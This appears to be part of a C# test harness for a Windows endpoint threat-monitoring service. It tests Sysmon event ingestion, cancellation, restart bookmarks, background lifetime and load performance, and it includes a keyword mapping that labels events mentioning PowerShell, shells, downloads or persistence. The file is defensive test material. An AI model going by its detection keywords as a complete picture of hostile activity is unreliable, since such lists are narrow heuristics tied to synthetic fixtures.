                    blockingNormalizer, store, new DetectionEngine(), new CaptureBus()).RunAsync(stopDuringWork.Token));
                await blockingNormalizer.Entered.WaitAsync(TimeSpan.FromSeconds(5));
                stopDuringWork.Cancel();
                blockingNormalizer.Release();
                await ThrowsCanceledAsync(interruptedRun, "Stopping during event normalization must cancel the in-flight operation cleanly.");
            }
            True(!(await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, 10)).Any(x => x.SourceEventId == "950"),
                "An interrupted event must not be partially committed.");
            True(await store.LoadCursorAsync("Sysmon") is null,
                "An interrupted event must leave the prior bookmark intact so the source can replay it after restart.");

            var first = EventXml(11, 951, "TargetFilename", @"C:\Fixture\lifecycle-first.bin", ("ProcessId", "951"));
            var continuous = new PausingReplaySource([new SysmonRecord(first, "lifecycle-951")]);
            using var stop = new CancellationTokenSource();
            var run = Task.Run(() => new ThreatMonitorPipeline(continuous, continuous, new SysmonEventNormalizer(), store,
                new DetectionEngine(), new CaptureBus()).RunAsync(stop.Token));

            var firstSeen = false;
            for (var attempt = 0; attempt < 200; attempt++)
            {
                if ((await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, 10)).Any(x => x.SourceEventId == "951"))
                {
                    firstSeen = true;
                    break;
                }
                await Task.Delay(10);
            }
            True(firstSeen, "Continuous pipeline must start and persist telemetry while its source remains open.");
            stop.Cancel();
            True(await Task.WhenAny(run, Task.Delay(TimeSpan.FromSeconds(5))) == run,
                "Cancellation must stop an idle continuous pipeline promptly.");
            await ThrowsCanceledAsync(run, "Expected cancellation to stop the first service run cleanly.");
            Equal("lifecycle-951", await store.LoadCursorAsync("Sysmon"),
                "A committed bookmark must survive a controlled service stop.");

            var resumed = new ReplaySysmonSource([
                new(first, "lifecycle-951"),
                new(EventXml(11, 952, "TargetFilename", @"C:\Fixture\lifecycle-second.bin", ("ProcessId", "952")), "lifecycle-952")
            ]);
            await new ThreatMonitorPipeline(resumed, resumed, new SysmonEventNormalizer(), store,
                new DetectionEngine(), new CaptureBus(), new FixedTimeProvider(Now)).RunAsync(CancellationToken.None);
            var events = await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, 10);
            Equal(2, events.Count, "Restart must ignore already committed telemetry and process the next event once.");
        }
        finally
        {
            SqliteConnection.ClearAllPools();
            if (File.Exists(path)) File.Delete(path);
            if (File.Exists(path + "-wal")) File.Delete(path + "-wal");
            if (File.Exists(path + "-shm")) File.Delete(path + "-shm");
        }
    }

    private static async Task BackgroundInputEofDoesNotStopMonitor()
    {
        using (var stop = new CancellationTokenSource())
        {
            var inputEnded = WindowsServiceDispatcher.WaitForStopInputAsync(new StringReader(string.Empty), stop);
            await Task.Delay(40);
            True(!stop.IsCancellationRequested, "Closing the Centre's redirected input stream must not stop D2 when background operation is enabled.");
            stop.Cancel();
            await inputEnded.WaitAsync(TimeSpan.FromSeconds(2));
        }

        using var explicitStop = new CancellationTokenSource();
        await WindowsServiceDispatcher.WaitForStopInputAsync(new StringReader("STOP\r\n"), explicitStop);
        True(explicitStop.IsCancellationRequested, "An explicit STOP command must still shut down the foreground D2 process.");
    }

    private static async Task DetachedD2SurvivesParentInputClosure()
    {
        var executable = Path.Combine(AppContext.BaseDirectory, "SentinelCore.Demon2.Service.exe");
        if (!File.Exists(executable)) throw new FileNotFoundException("D2 executable was not copied beside its test harness.", executable);
        var dataDirectory = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-detached-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dataDirectory);

        using var process = new System.Diagnostics.Process();
        process.StartInfo = new System.Diagnostics.ProcessStartInfo(executable)
        {
            UseShellExecute = false,
            CreateNoWindow = true,
            RedirectStandardInput = true,
            RedirectStandardOutput = true,
            RedirectStandardError = true
        };
        process.StartInfo.ArgumentList.Add("--data-dir");
        process.StartInfo.ArgumentList.Add(dataDirectory);
        process.EnableRaisingEvents = true;
        process.OutputDataReceived += (_, _) => { };
        process.ErrorDataReceived += (_, _) => { };

        try
        {
            True(process.Start(), "D2 foreground process should start for the detached-lifetime integration check.");
            process.BeginOutputReadLine();
            process.BeginErrorReadLine();
            await Task.Delay(750);
            True(!process.HasExited, "D2 should remain alive before its parent closes stdin.");
            process.StandardInput.Close();
            await Task.Delay(1_500);
            True(!process.HasExited, "D2 must keep monitoring after its parent closes stdin in background mode.");
        }
        finally
        {
            if (!process.HasExited)
            {
                process.Kill(entireProcessTree: true);
                await process.WaitForExitAsync().WaitAsync(TimeSpan.FromSeconds(5));
            }
            var resolved = Path.GetFullPath(dataDirectory);
            var tempRoot = Path.GetFullPath(Path.GetTempPath()).TrimEnd(Path.DirectorySeparatorChar) + Path.DirectorySeparatorChar;
            var directoryInfo = new DirectoryInfo(resolved);
            if (!resolved.StartsWith(tempRoot, StringComparison.OrdinalIgnoreCase) || directoryInfo.Attributes.HasFlag(FileAttributes.ReparsePoint))
                throw new InvalidOperationException($"Refusing to remove unexpected D2 integration-test data directory: {resolved}");
            if (Directory.Exists(resolved)) Directory.Delete(resolved, recursive: true);
        }
    }

    private static async Task SustainedLoadPerformance()
    {
        const int validCount = 256;
        var path = Path.Combine(Path.GetTempPath(), "sentinelcore-d2-perf-" + Guid.NewGuid().ToString("N") + ".sqlite");
        try
        {
            var records = Enumerable.Range(0, validCount)
                .Select(i => new SysmonRecord(EventXml(11, 3000 + i, "TargetFilename", $@"C:\Perf\event-{i:D4}.bin", ("ProcessId", (3000 + i).ToString())), $"perf-{i:D4}"))
                .Append(new SysmonRecord("<Event><malformed", "perf-invalid"))
                .ToArray();
            var source = new ReplaySysmonSource(records);
            var normalizer = new RecordingNormalizer(new SysmonEventNormalizer());
            await using var store = new SqliteEventStore(path, TimeSpan.FromDays(1));
            using var process = System.Diagnostics.Process.GetCurrentProcess();
            process.Refresh();
            var cpuBefore = process.TotalProcessorTime;
            var memoryBefore = GC.GetTotalMemory(true);
            var workingSetBefore = process.WorkingSet64;
            var allocatedBefore = GC.GetTotalAllocatedBytes(true);
            var timer = System.Diagnostics.Stopwatch.StartNew();
            await new ThreatMonitorPipeline(source, source, normalizer, store, new DetectionEngine(), new CaptureBus())
                .RunAsync(CancellationToken.None);
            timer.Stop();
            process.Refresh();

            var events = await store.LoadRecentEventsAsync(DateTimeOffset.MinValue, validCount + 1);
            var findings = await store.LoadFindingsAsync();
            var rejected = normalizer.Rejections.Count;
            var dropped = source.GetHealth().DroppedCount;
            var cpu = process.TotalProcessorTime - cpuBefore;
            var managedDelta = GC.GetTotalMemory(false) - memoryBefore;
            var workingSetDelta = process.WorkingSet64 - workingSetBefore;
            var allocated = GC.GetTotalAllocatedBytes(false) - allocatedBefore;
            var meanMicros = timer.Elapsed.TotalMilliseconds * 1000 / validCount;
            var cpuPercent = timer.Elapsed.TotalMilliseconds == 0 ? 0 : cpu.TotalMilliseconds / timer.Elapsed.TotalMilliseconds * 100;
            var queueDepth = source.GetHealth().QueueDepth;
            var throughput = timer.Elapsed.TotalSeconds == 0 ? 0 : events.Count / timer.Elapsed.TotalSeconds;
            var stageTimer = System.Diagnostics.Stopwatch.StartNew();
            var last = events.OrderBy(x => x.TimestampUtc).ThenBy(x => x.EventId, StringComparer.Ordinal).Last();
            var related = await new TemporalCorrelator(store).GetRelatedEventsAsync(last);
            stageTimer.Stop();
            var correlationMs = stageTimer.Elapsed.TotalMilliseconds;
            stageTimer.Restart();
            var detectionResult = new DetectionEngine().Evaluate(last, related, DateTimeOffset.UtcNow);
            stageTimer.Stop();
            var detectionMicros = stageTimer.Elapsed.TotalMilliseconds * 1000;
            Console.WriteLine($"PERF|events={events.Count}|rejected={rejected}|queueDepth={queueDepth}|dropped={dropped}|findings={findings.Count}|throughputEventsPerSec={throughput:F2}|elapsedMs={timer.Elapsed.TotalMilliseconds:F2}|meanPipelineMicros={meanMicros:F2}|correlationMs={correlationMs:F2}|detectionMicros={detectionMicros:F2}|cpuPercent={cpuPercent:F2}|managedDeltaBytes={managedDelta}|workingSetDeltaBytes={workingSetDelta}|allocatedBytes={allocated}");
            Equal(validCount, events.Count, "Sustained replay must process all valid input records.");
            Equal(1, rejected, "Sustained replay must isolate its one malformed event.");
            Equal(0L, dropped, "The bounded fixture source must report no dropped events.");
            Equal(0, findings.Count, "Distinct ordinary file writes must not invent threat findings.");
        }
        finally
        {
            SqliteConnection.ClearAllPools();
            if (File.Exists(path)) File.Delete(path);
            if (File.Exists(path + "-wal")) File.Delete(path + "-wal");
            if (File.Exists(path + "-shm")) File.Delete(path + "-shm");
        }
    }

    private static async Task ThrowsCanceledAsync(Task task, string message)
    {
        try { await task; }
        catch (OperationCanceledException) { return; }
        throw new InvalidOperationException(message);
    }

    private static async Task<List<CanonicalEvent>> LoadCase(string id)
    {
        var fixture = Path.Combine(AppContext.BaseDirectory, "Fixtures", "Demon2_Training.sqlite");
        await using var connection = new SqliteConnection(new SqliteConnectionStringBuilder { DataSource = fixture, Mode = SqliteOpenMode.ReadOnly }.ToString());
        await connection.OpenAsync();
        return await ReadScenarioEvents(connection, id);
    }

    private static async Task<List<CanonicalEvent>> ReadScenarioEvents(SqliteConnection connection, string id)
    {
        var events = new List<CanonicalEvent>();
        await using var command = connection.CreateCommand();
        command.CommandText = "SELECT event_id,ts_utc,source,event_type,process,parent_process,object_path,remote_host,details_json FROM events WHERE scenario_id=$id ORDER BY sequence_no;";
        command.Parameters.AddWithValue("$id", id);
        await using var reader = await command.ExecuteReaderAsync();
        while (await reader.ReadAsync())
        {
            var eventId = reader.GetString(0);
            var timestamp = DateTimeOffset.Parse(reader.GetString(1));
            var source = reader.GetString(2);
            var kind = reader.GetString(3);
            var process = reader.IsDBNull(4) ? null : reader.GetString(4);
            var parent = reader.IsDBNull(5) ? null : reader.GetString(5);
            var path = reader.IsDBNull(6) ? null : reader.GetString(6);
            var host = reader.IsDBNull(7) ? null : reader.GetString(7);
            using var details = JsonDocument.Parse(reader.GetString(8));
            var sequence = details.RootElement.TryGetProperty("sequence_text", out var text) ? text.GetString() : null;
            var fields = new Dictionary<string, string>(StringComparer.Ordinal) { ["synthetic"] = "true", ["fixtureText"] = sequence ?? "" };
            var eventType = FixtureEventType(kind, process, sequence);
            events.Add(new CanonicalEvent(eventId, timestamp, source, eventId, "fixture-host", eventType,
                process is null ? null : StablePid(id, process), null,
                parent is null ? null : StablePid(id, parent), null,
                process, null, null, path, host, null, null, null, fields));
        }
        return events;
    }

    private static ThreatEventType FixtureEventType(string sourceType, string? process, string? description)
    {
        var text = StripDiacritics($"{process} {description}");
        var kind = sourceType.Trim().ToUpperInvariant();
        if (kind == "NETWORK_ACTIVITY" || text.Contains("envoie flux", StringComparison.OrdinalIgnoreCase)) return ThreatEventType.NETWORK_CONNECTION;
        if (kind == "IMAGE_LOAD" || text.Contains("image load", StringComparison.OrdinalIgnoreCase)) return ThreatEventType.IMAGE_LOAD;
        if (kind == "PROCESS_ACCESS" || text.Contains("processaccess", StringComparison.OrdinalIgnoreCase)) return ThreatEventType.PROCESS_ACCESS;
        if (text.Contains("persistance", StringComparison.OrdinalIgnoreCase) || text.Contains("registre", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("tache fixture", StringComparison.OrdinalIgnoreCase) || text.Contains("tache planifiee", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("startup", StringComparison.OrdinalIgnoreCase)) return ThreatEventType.PERSISTENCE_CHANGE;
        if (text.Contains("telechargement", StringComparison.OrdinalIgnoreCase) || text.Contains("marque internet", StringComparison.OrdinalIgnoreCase))
            return ThreatEventType.DOWNLOAD_OBSERVED;
        if (text.Contains("powershell", StringComparison.OrdinalIgnoreCase) || text.Contains("script-host", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("script host", StringComparison.OrdinalIgnoreCase) || text.Contains("interpreteur", StringComparison.OrdinalIgnoreCase) ||
            text.Contains("shell", StringComparison.OrdinalIgnoreCase) || text.Contains("script dans", StringComparison.OrdinalIgnoreCase))
            return ThreatEventType.SCRIPT_ACTIVITY;
        return kind == "PROCESS_ACTIVITY" ? ThreatEventType.PROCESS_STARTED : ThreatEventType.FILE_CREATED_OR_CHANGED;
    }

    private static string StripDiacritics(string value)
    {
        if (value.Contains('Ã') || value.Contains('Â') || value.Contains("â€", StringComparison.Ordinal))
        {
            var repaired = System.Text.Encoding.UTF8.GetString(System.Text.Encoding.Latin1.GetBytes(value));
            if (!repaired.Contains('\uFFFD') && repaired.Count(c => c is 'Ã' or 'Â') < value.Count(c => c is 'Ã' or 'Â'))
                value = repaired;
        }
        var decomposed = value.Normalize(System.Text.NormalizationForm.FormD);
        return string.Concat(decomposed.Where(c => System.Globalization.CharUnicodeInfo.GetUnicodeCategory(c) !=
            System.Globalization.UnicodeCategory.NonSpacingMark)).Normalize(System.Text.NormalizationForm.FormC);
    }

    private static int StablePid(string scenario, string process)
    {
        var hash = SHA256.HashData(System.Text.Encoding.UTF8.GetBytes(scenario + "|" + process.ToLowerInvariant()));
        return BitConverter.ToInt32(hash, 0) & 0x7fffffff;
    }

    private static string StableProcessGuid(string scenario, string process)
    {
        var hash = SHA256.HashData(System.Text.Encoding.UTF8.GetBytes(scenario + "|" + process.ToLowerInvariant()));
        return "{" + new Guid(hash.AsSpan(0, 16)).ToString() + "}";
    }

    private static bool ContainsAny(string text, params string[] values) =>
        values.Any(value => text.Contains(value, StringComparison.OrdinalIgnoreCase));

    private static string EventXml(int id, int recordId, string key, string value, params (string Key, string Value)[] rest)
    {
        var data = string.Join("", new[] { (key, value) }.Concat(rest).Select(x => $"<Data Name=\"{x.Item1}\">{System.Security.SecurityElement.Escape(x.Item2)}</Data>"));
        return $"<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><EventID>{id}</EventID><EventRecordID>{recordId}</EventRecordID><TimeCreated SystemTime=\"2026-11-21T12:00:00.000Z\"/><Security UserID=\"S-1-5-18\"/></System><EventData>{data}</EventData></Event>";
    }

    private static CanonicalEvent MakeEvent(string id, ThreatEventType type, DateTimeOffset at, int? processId = null, int? parentId = null,
        string? image = null, string? path = null, string? remote = null, IReadOnlyDictionary<string, string>? fields = null) =>
        new(id, at, "SyntheticFixture", id, "fixture-host", type, processId, null, parentId, null, image, null, null, path, remote, null, null, null, fields);

    private static ThreatFinding MakeFinding(string rule, IReadOnlyList<string> evidence) =>
        new(Guid.NewGuid().ToString("N"), "test-case", rule, 1, ThreatSeverity.high, .8, Now, Now,
            "Synthetic test finding", [], evidence, [], Now.AddMinutes(1));

    private static void True(bool value, string message) { if (!value) throw new InvalidOperationException(message); }
    private static void Throws<T>(Action action, string message) where T : Exception
    { try { action(); } catch (T) { return; } throw new InvalidOperationException(message); }
    private static async Task ThrowsAsync<T>(Func<Task> action, string message) where T : Exception
    {
        try { await action(); }
        catch (T) { return; }
        throw new InvalidOperationException(message);
    }
    private static void Equal<T>(T expected, T actual, string message)
    { if (!EqualityComparer<T>.Default.Equals(expected, actual)) throw new InvalidOperationException($"{message} Expected {expected}, got {actual}."); }

    private sealed class DisconnectedTextWriter : TextWriter
    {
        public override System.Text.Encoding Encoding => System.Text.Encoding.UTF8;
        public override void Write(string? value) => throw new IOException("The Centre output pipe has closed.");
        public override void WriteLine(string? value) => throw new IOException("The Centre output pipe has closed.");
        public override void Write(char value) => throw new IOException("The Centre output pipe has closed.");
        public override void Flush() => throw new IOException("The Centre output pipe has closed.");
    }
}
